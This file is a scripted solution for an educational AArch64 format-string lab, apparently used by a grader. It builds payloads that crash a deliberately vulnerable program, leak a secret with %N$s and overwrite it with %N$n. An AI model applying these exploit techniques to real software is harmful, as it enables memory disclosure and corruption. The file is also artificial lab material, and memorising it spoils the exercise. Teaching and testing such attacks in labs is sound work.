#!/bin/bash
# Scripted solution for the AArch64 format-string lab (formatstring-arm64).
# Runs as the lab user in the grade container, driven by labrun.py on the native
# arm64 runner.  Demonstrates the three attacks the manual teaches: crash, leak
# (print secret[1] via %N$s), and modify (write 0xa into secret[1] via %N$n).
# Emits FMT_SOLVED when the modify lands.
cd "$HOME" || exit 2
echo "[*] arch: $(uname -m)  user: $(id -un)"
# ASLR is disabled for the vul_prog PROCESS ONLY (setarch -R, inside the driver);
# this makes NO change to any host kernel setting (a lab must never touch the host).
gcc -fno-stack-protector -g -o vul_prog vul_prog.c 2>/dev/null
[ -x ./vul_prog ] || { echo "no vul_prog"; echo FMT_FAILED; exit 2; }

cat > /tmp/fmt_drv.py <<'PY'
import subprocess, struct, re, sys, shutil, platform
LRC=0
# Disable ASLR for the vul_prog PROCESS only (ADDR_NO_RANDOMIZE) so the PIE load
# base is stable across the discovery run and the attack run.  This touches NO
# host kernel setting; the old 'sudo sysctl kernel.randomize_va_space' did, and a
# lab must never change a host setting.
PFX=[]
if shutil.which('setarch'):
    for _cand in (['setarch','-R'], ['setarch', platform.machine(), '-R']):
        try:
            if subprocess.run(_cand+['true'], stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL, timeout=5).returncode==0:
                PFX=_cand; break
        except Exception:
            pass
def run(payload, intval=b'1'):
    global LRC
    p=subprocess.run(PFX+['./vul_prog'], input=intval+b'\n'+payload+b'\n',
                     stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=10)
    LRC=p.returncode
    return p.stdout.decode('latin1')

# --- discovery: find secret[1]'s heap address and the arg slot of user_input[0] ---
out=run(b'BBBBBBBB' + b'|%p'*20)
m=re.search(r"secret\[1\]'s address is (0x[0-9a-fA-F]+)", out)
secret1=int(m.group(1),16) if m else None
K0=None
for line in out.splitlines():
    if line.startswith('BBBBBBBB|'):
        fields=line.split('|')
        for i,f in enumerate(fields[1:], start=1):
            try:
                if int(f.strip(),16)==0x4242424242424242: K0=i; break
            except ValueError: pass
        break
print("[*] secret[1] addr = %s ; user_input slot K0 = %s" % (hex(secret1) if secret1 else None, K0))
if secret1 is None or K0 is None:
    print("DISCOVERY_FAILED"); sys.exit(1)

def payload_tail(spec_fmt, lead_count):
    # place an 8-byte value at the first 8-aligned offset >= len(fmt); the %...$ that
    # consumes it is slot K0 + off/8.  lead_count chars are printed before the spec.
    off=8
    while True:
        slot=K0+off//8
        fmt=('.'*lead_count + (spec_fmt % slot)).encode()
        no=((len(fmt)+7)//8)*8
        if no==off: break
        off=no
    return fmt, off, slot

# --- crash: dereference argument slots as strings / write through them ---
crashed=False
for cp in [b'%s'*15, b'%n%n%n%n%n%n%n%n', b'%20$s%25$s%30$s']:
    c=run(cp)
    if LRC!=0 or 'Segmentation' in c or 'stack smashing' in c:
        crashed=True; break
print("[*] crash attack -> %s (rc=%d)" % ('crash observed' if crashed else 'no crash', LRC))

# --- leak: print the ascii char stored in secret[1] via %slot$s ---
fmt,off,slot=payload_tail('%%%d$s', 0)
leakpay=fmt + b'.'*(off-len(fmt)) + struct.pack('<Q', secret1)
lout=run(leakpay)
# the echoed format line is the one right before "The original secrets:"
lines=lout.splitlines()
echo=''
for i,l in enumerate(lines):
    if l.startswith('The original secrets:') and i>0: echo=lines[i-1]
# secret[1] value as its ascii char
exp_char=chr(0x41)  # placeholder; compute from printed secrets
mo=re.search(r"The original secrets: 0x[0-9a-f]+ -- 0x([0-9a-f]+)", lout)
sval=int(mo.group(1),16) if mo else None
exp_char=chr(sval) if sval and 0x20<=sval<0x7f else None
leaked = exp_char is not None and exp_char in echo
print("[*] leak attack (%%%d$s) -> echo=%r ; secret char %r leaked=%s" % (slot, echo[:40], exp_char, leaked))

# --- modify: write 0xa (10) into secret[1] via %slot$n ---
fmt,off,slot=payload_tail('%%%d$n', 10)
wpay=fmt + b'.'*(off-len(fmt)) + struct.pack('<Q', secret1)
wout=run(wpay)
mn=re.search(r"The new secrets: *0x[0-9a-f]+ -- 0x([0-9a-f]+)", wout)
newval=mn.group(1) if mn else None
print("[*] modify attack (%%%d$n) -> new secret[1] = 0x%s (want 0xa)" % (slot, newval))
if newval=='a':
    print("FMT_SOLVED")
else:
    print("FMT_FAILED")
PY
python3 /tmp/fmt_drv.py
